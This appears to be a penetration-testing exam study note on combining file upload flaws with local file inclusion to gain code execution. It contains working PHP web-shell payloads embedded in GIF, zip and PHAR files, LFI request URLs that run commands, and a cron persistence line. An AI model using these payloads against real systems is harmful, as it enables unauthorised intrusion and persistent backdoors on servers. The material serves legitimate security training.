```markdown
---
tags:
  - cpts
  - penetration-testing
  - "file-upload-lfi-combinations"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# File Upload + LFI Combinations

> **🎯 Objective:** Understand how to combine file upload vulnerabilities with LFI to achieve RCE.

---

## 📋 Overview

Combining file upload vulnerabilities with Local File Inclusion (LFI) creates powerful attack vectors for achieving Remote Code Execution (RCE) when direct wrappers are not available. This guide covers techniques such as malicious image uploads, zip wrapper technique, and PHAR archive exploitation.

**Key Concepts:**
- **File Upload Vulnerabilities:** Uploading files to a web server.
- **LFI Exploitation:** Including uploaded files via LFI vulnerabilities.
- **RCE Achievements:** Executing arbitrary code on the target system.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Discover upload directory locations
ffuf -w directories.txt:FUZZ -u "http://target.com/lfi.php?file=FUZZ/shell.gif"
```

### Service-Specific Enumeration
```bash
# Source code disclosure for paths
curl http://target.com/upload.php | grep 'upload'
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| File upload without validation | High | Critical |
| LFI vulnerability in PHP scripts | Medium | High |
| Missing security headers | Low | Medium |

### Misconfiguration Checklist
- [ ] Unrestricted file uploads
- [ ] Lack of input sanitization for file paths
- [ ] Insecure directory permissions

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Malicious Image Upload
```bash
# Create malicious image with embedded PHP
echo 'GIF89a<?php system($_GET["cmd"]); ?>' > shell.gif
```

**Step 2: Upload via Web Interface**
- Bypass extension filters by renaming the file to a legitimate format.

**Step 3: Execute via LFI**
```bash
# Include uploaded image as PHP
http://target.com/lfi.php?file=../../../../var/www/uploads/shell.gif&cmd=id
```

### Attack Vector 2: Zip Wrapper Technique
```php
# Create PHP shell and zip it
echo '<?php system($_GET["cmd"]); ?>' > shell.php
zip shell.zip shell.php
mv shell.zip shell.jpg
```

**Step 2: Upload and Execute**
```bash
# Include PHAR content
http://target.com/lfi.php?file=zip://path/to/shell.jpg%23shell.php&cmd=id
```

### Attack Vector 3: Phar Wrapper Technique
```php
<?php
$phar = new Phar('shell.phar');
$phar->startBuffering();
$phar->addFromString('shell.txt', '<?php system($_GET["cmd"]); ?>');
$phar->setStub('<?php __HALT_COMPILER(); ?>');
$phar->stopBuffering();
?>
```

**Step 2: Execute via PHAR Wrapper**
```bash
# Include PHAR content
http://target.com/lfi.php?file=phar://uploads/shell.jpg/shell.txt&cmd=id
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Check for writable directories
find / -type d -perm -0222 -exec ls -ld {} \;
```

### Persistence & Lateral Movement
```bash
# Add cron job for persistence
echo "* * * * * /path/to/shell.php" > /etc/cron.d/persistent_shell
```

---

## 🗺️ Exam Mental Model

```text
File Upload + LFI -> Malicious Image -> PHP in Image Files -> Execute via LFI
File Upload + LFI -> Zip Wrapper Technique -> Create PHP Shell -> Include PHAR Content
File Upload + LFI -> Phar Wrapper Technique -> Create PHAR Archive -> Execute via PHAR
```

> [!SUCCESS] File Upload + LFI Rule of Thumb
> Use file upload vulnerabilities to inject malicious content and exploit LFI for RCE.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Unrestricted file uploads | Monitor web server logs | Implement strict file validation rules |
| LFI vulnerability | Enable WAF rules | Sanitize user inputs |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Combine file upload and LFI to achieve RCE.
> 2. Use techniques like PHP in images, zip wrappers, and PHAR archives.
> 3. Discover upload directories through enumeration.

---

## 🔗 Related Topics

- [[File Upload Vulnerabilities]]
- [[Local File Inclusion (LFI)]]
- [[Remote Code Execution (RCE)]]

---

## 🧪 Practice

- [ ] HTB Room: File Upload + LFI
- [ ] CTF Challenge: Malicious Image Upload
- [ ] Reproduce exploit manually without tools
```